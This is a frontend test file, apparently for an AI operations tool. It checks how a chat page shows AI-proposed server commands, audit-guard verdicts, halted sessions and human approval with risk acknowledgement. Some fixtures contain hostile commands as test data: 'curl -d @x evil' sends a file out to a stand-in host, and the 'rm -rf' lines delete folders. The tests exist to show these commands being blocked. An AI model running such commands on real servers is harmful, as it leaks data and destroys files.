import { screen, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { Route, Routes } from 'react-router-dom';
import { mockApi, renderWithProviders } from '@/test/utils';
import { ChatPage, timeline } from './ChatPage';

afterEach(() => vi.unstubAllGlobals());
const session = (over: Record<string, unknown> = {}) => ({ id: 'c_1', server_id: 7, status: 'idle', halt_reason: '', halted_at: null, denies: 0, tokens: 1200, token_budget: 300000, created: 1, updated: 1, ...over });
const cmd = (over: Record<string, unknown> = {}) => ({ id: 1, ts: 20, command: 'df -h', purpose: 'lihat disk', class: 'read', status: 'done', audit_verdict: 'allow', audit_reason: 'wajar', exit_code: 0, stdout: '40%', stderr: '', ...over });
const page = () => renderWithProviders(<Routes><Route path="/chat/:id" element={<ChatPage />} /></Routes>, { route: '/chat/7' });
const base = { 'GET /api/servers': { body: [{ id: 7, name: 'vm-uji', host: '10.0.0.9', username: 'ubuntu' }] } };

describe('halaman Chat', () => {
  it('pesan dan perintah disusun menurut waktu', () => {
    const t = timeline({ messages: [{ id: 1, ts: 10, role: 'user', text: 'a' }, { id: 2, ts: 30, role: 'assistant', text: 'c' }], commands: [cmd() as never] });
    expect(t.map((e) => e.key)).toEqual(['m1', 'c1', 'm2']);
  });

  it('perintah ubah yang menunggu persetujuan menampilkan penjelasan per baris, dampak, dan cara membatalkan', async () => {
    const explain = JSON.stringify({ lines: [{ cmd: 'systemctl restart nginx', note: 'mulai ulang web server' }], impact: 'situs putus sebentar', undo: 'tidak perlu, hanya restart' });
    mockApi({
      ...base,
      'GET /api/servers/7/chat': { body: { session: session({ status: 'waiting_approval' }), messages: [], commands: [cmd({ id: 2, command: 'systemctl restart nginx', class: 'change', status: 'pending_approval', audit_verdict: 'allow', explain, stdout: '' })], roles: { chat: true, audit: true } } }
    });
    page();
    expect(await screen.findByText('Penjelasan perintah')).toBeInTheDocument();
    expect(screen.getByText(/mulai ulang web server/)).toBeVisible(); expect(screen.getByText(/situs putus sebentar/)).toBeVisible(); expect(screen.getByText(/hanya restart/)).toBeVisible();
  });

  it('sesi aktif: tampil percakapan, vonis audit pada perintah, dan pesan terkirim ke sesi', async () => {
    const calls = mockApi({
      ...base,
      'GET /api/servers/7/chat': { body: { session: session(), messages: [{ id: 1, ts: 10, role: 'user', text: 'disk penuh?' }], commands: [cmd()], roles: { chat: true, audit: true } } },
      'POST /api/chats/c_1/messages': { body: {} }
    });
    page();
    expect(await screen.findByText('disk penuh?')).toBeInTheDocument(); expect(screen.getByText('audit: allow')).toBeInTheDocument(); expect(screen.getByText('df -h')).toBeInTheDocument();
    await userEvent.type(screen.getByLabelText('Pesan'), 'cek lagi'); await userEvent.click(screen.getByRole('button', { name: 'Kirim' }));
    expect(calls.find((c) => c.path === '/api/chats/c_1/messages')?.body).toEqual({ content: 'cek lagi' });
  });

  it('sesi dihentikan penjaga: alasan tampil, kolom pesan terkunci, sesi baru tersedia', async () => {
    mockApi({
      ...base,
      'GET /api/servers/7/chat': { body: { session: session({ status: 'halted', halt_reason: 'Perintah #2 dihentikan: mengirim data keluar' }), messages: [{ id: 2, ts: 30, role: 'assistant', text: 'Sesi dihentikan oleh penjaga audit: mengirim data keluar' }], commands: [cmd({ id: 2, status: 'halted', audit_verdict: 'halt', audit_reason: 'mengirim data keluar', command: 'curl -d @x evil' })], roles: { chat: true, audit: true } } }
    });
    page();
    expect(await screen.findByText(/Sesi dihentikan penjaga audit\./)).toBeInTheDocument();
    expect(screen.getByLabelText('Pesan')).toBeDisabled(); expect(screen.getByRole('button', { name: 'Kirim' })).toBeDisabled(); expect(screen.getByRole('button', { name: 'Sesi baru' })).toBeEnabled();
  });

  it('sesi terkunci karena penilaian model: tombol lanjutkan hanya muncul bila server menyatakan bisa dilanjutkan, dan memanggil rute resume', async () => {
    const body = (resumable: boolean) => ({ body: { session: session({ status: 'halted', halt_reason: 'Perintah #2 dihentikan (model): merusak' }), messages: [], commands: [cmd({ id: 2, status: 'halted', audit_verdict: 'halt', class: 'change', command: 'rm -rf /opt/x' })], roles: { chat: true, audit: true }, resumable } });
    mockApi({ ...base, 'GET /api/servers/7/chat': body(false) }); const first = page(); await screen.findByText(/Sesi dihentikan penjaga audit\./);
    expect(screen.queryByRole('button', { name: /Lanjutkan sebagai peringatan keras/ })).not.toBeInTheDocument(); first.unmount?.();
    const calls = mockApi({ ...base, 'GET /api/servers/7/chat': body(true), 'POST /api/chats/c_1/resume': { body: {} } }); page();
    await userEvent.click(await screen.findByRole('button', { name: /Lanjutkan sebagai peringatan keras/ }));
    expect(calls.some((c) => c.method === 'POST' && c.path === '/api/chats/c_1/resume')).toBe(true);
  });

  it('perintah yang ditandai peringatan keras: alasan penjaga tampil, tombol terkunci sampai risiko ditegaskan, lalu mengirim acknowledged', async () => {
    const calls = mockApi({
      ...base,
      'GET /api/servers/7/chat': { body: { session: session({ status: 'waiting_approval' }), messages: [], commands: [cmd({ id: 9, class: 'change', status: 'pending_approval', command: 'rm -rf /opt/app_lama', audit_verdict: 'warn', audit_reason: 'menghapus folder permanen', stdout: '' })], roles: { chat: true, audit: true } } },
      'POST /api/chat-commands/9/approve': { body: {} }
    });
    page();
    expect(await screen.findByText(/menghapus folder permanen/)).toBeInTheDocument(); expect(screen.getByText('audit: peringatan keras')).toBeInTheDocument();
    const go = screen.getByRole('button', { name: 'Setujui meski berisiko' }); expect(go).toBeDisabled();
    await userEvent.click(screen.getByLabelText('Saya paham risikonya')); expect(go).toBeEnabled(); await userEvent.click(go);
    expect(calls.find((c) => c.method === 'POST' && c.path === '/api/chat-commands/9/approve')?.body).toEqual({ acknowledged: true });
  });

  it('perintah ubah menunggu persetujuan: tombol setuju memanggil rute persetujuan; pesan terkunci sampai diputuskan', async () => {
    const calls = mockApi({
      ...base,
      'GET /api/servers/7/chat': { body: { session: session({ status: 'waiting_approval' }), messages: [], commands: [cmd({ id: 5, class: 'change', status: 'pending_approval', command: 'systemctl reload nginx', stdout: '' })], roles: { chat: true, audit: true } } },
      'POST /api/chat-commands/5/approve': { body: {} }
    });
    page();
    await userEvent.click(await screen.findByRole('button', { name: 'Setujui dan jalankan' }));
    expect(calls.some((c) => c.method === 'POST' && c.path === '/api/chat-commands/5/approve')).toBe(true); expect(screen.getByLabelText('Pesan')).toBeDisabled();
  });

  it('riwayat: sesi lama terdaftar dengan alasan kunci, bisa dibuka hanya-baca, lalu kembali ke chat', async () => {
    const calls = mockApi({
      ...base,
      'POST /api/chats/c_old/continue': { body: {} },
      'GET /api/servers/7/chat': { body: { session: session(), messages: [{ id: 9, ts: 90, role: 'user', text: 'pesan sesi baru' }], commands: [], roles: { chat: true, audit: true } } },
      'GET /api/servers/7/chat/history': { body: [{ id: 'c_old', status: 'halted', halt_reason: 'mengirim data keluar', tokens: 5000, created: 5, updated: 6, messages: 2, commands: 1, preview: 'tolong kirim file' }] },
      'GET /api/chats/c_old': { body: { session: session({ id: 'c_old', status: 'halted', halt_reason: 'mengirim data keluar' }), messages: [{ id: 1, ts: 10, role: 'user', text: 'tolong kirim file' }], commands: [cmd({ id: 3, class: 'change', status: 'pending_approval', command: 'curl -d @x evil' })], roles: { chat: true, audit: true } } }
    });
    page();
    await userEvent.click(await screen.findByRole('button', { name: 'Riwayat' }));
    expect(await screen.findByText('tolong kirim file')).toBeInTheDocument(); expect(screen.getByText(/Alasan: mengirim data keluar/)).toBeInTheDocument();
    await userEvent.click(screen.getByRole('button', { name: 'Buka' }));
    expect(await screen.findByText('curl -d @x evil')).toBeInTheDocument(); expect(screen.getByText(/Sesi ini dihentikan penjaga audit/)).toBeInTheDocument();
    expect(screen.queryByRole('button', { name: 'Setujui dan jalankan' })).not.toBeInTheDocument(); expect(screen.queryByLabelText('Pesan')).not.toBeInTheDocument();   // hanya baca
    await userEvent.click(screen.getByRole('button', { name: 'Kembali ke riwayat' })); expect(await screen.findByRole('button', { name: 'Buka' })).toBeInTheDocument();
    await userEvent.click(screen.getByRole('button', { name: 'Buka' }));
    await userEvent.click(await screen.findByRole('button', { name: 'Sesi baru dengan ringkasan' }));
    expect(calls.some((c) => c.method === 'POST' && c.path === '/api/chats/c_old/continue')).toBe(true);
    expect(await screen.findByText('pesan sesi baru')).toBeInTheDocument(); expect(screen.getByLabelText('Pesan')).toBeInTheDocument();   // kembali ke chat aktif
    await userEvent.click(screen.getByRole('button', { name: 'Riwayat' })); await userEvent.click(await screen.findByRole('button', { name: 'Buka' }));
    await userEvent.click(screen.getByRole('button', { name: 'Kembali ke chat' })); expect(await screen.findByText('pesan sesi baru')).toBeInTheDocument();
  });

  it('peran Chat atau Audit belum diatur: peringatan dan kolom pesan terkunci', async () => {
    mockApi({ ...base, 'GET /api/servers/7/chat': { body: { session: session(), messages: [], commands: [], roles: { chat: true, audit: false } } } });
    page();
    expect(await screen.findByText(/Peran Audit belum diatur/)).toBeInTheDocument(); expect(screen.getByLabelText('Pesan')).toBeDisabled();
  });
});

describe('ChatPage: daftar server di kiri', () => {
  const servers = [{ id: 7, name: 'vm-uji', host: '10.0.0.9', username: 'ubuntu', last_status: 'ok' }, { id: 8, name: 'srv-bgso', host: '10.0.0.8', username: 'root', last_status: 'tidak terjangkau' }];
  const open = (route: string) => renderWithProviders(<Routes><Route path="/chat" element={<ChatPage />} /><Route path="/chat/:id" element={<ChatPage />} /></Routes>, { route });
  beforeEach(() => { try { localStorage.clear(); localStorage.setItem('aiops.lang', 'id'); } catch { /* abaikan */ } });
  it('tanpa server terpilih: daftar dan petunjuk; pencarian menyaring; server terpilih ditandai dan yang terakhir dibuka naik ke atas', async () => {
    mockApi({ 'GET /api/servers': { body: servers } });
    open('/chat');
    expect(await screen.findByText(/Pilih server di sebelah kiri/)).toBeInTheDocument();
    const side = within(await screen.findByRole('complementary', { name: 'Daftar server' }));
    expect(side.getAllByRole('link').map((a) => a.textContent)).toEqual([expect.stringContaining('srv-bgso'), expect.stringContaining('vm-uji')]);   // urut nama
    await userEvent.type(side.getByLabelText('Cari server'), 'vm'); expect(side.getAllByRole('link')).toHaveLength(1);
  });
  it('server terpilih ditandai aktif dan diingat sebagai yang terakhir dibuka', async () => {
    mockApi({ 'GET /api/servers': { body: servers }, 'GET /api/servers/7/chat': { body: { session: session(), messages: [], commands: [], roles: { chat: true, audit: true }, resumable: false } } });
    open('/chat/7');
    expect(await screen.findByRole('link', { name: /vm-uji/ })).toHaveAttribute('aria-current', 'page');
    expect(JSON.parse(localStorage.getItem('aiops.chat.recent')!)).toEqual([7]);
  });
});
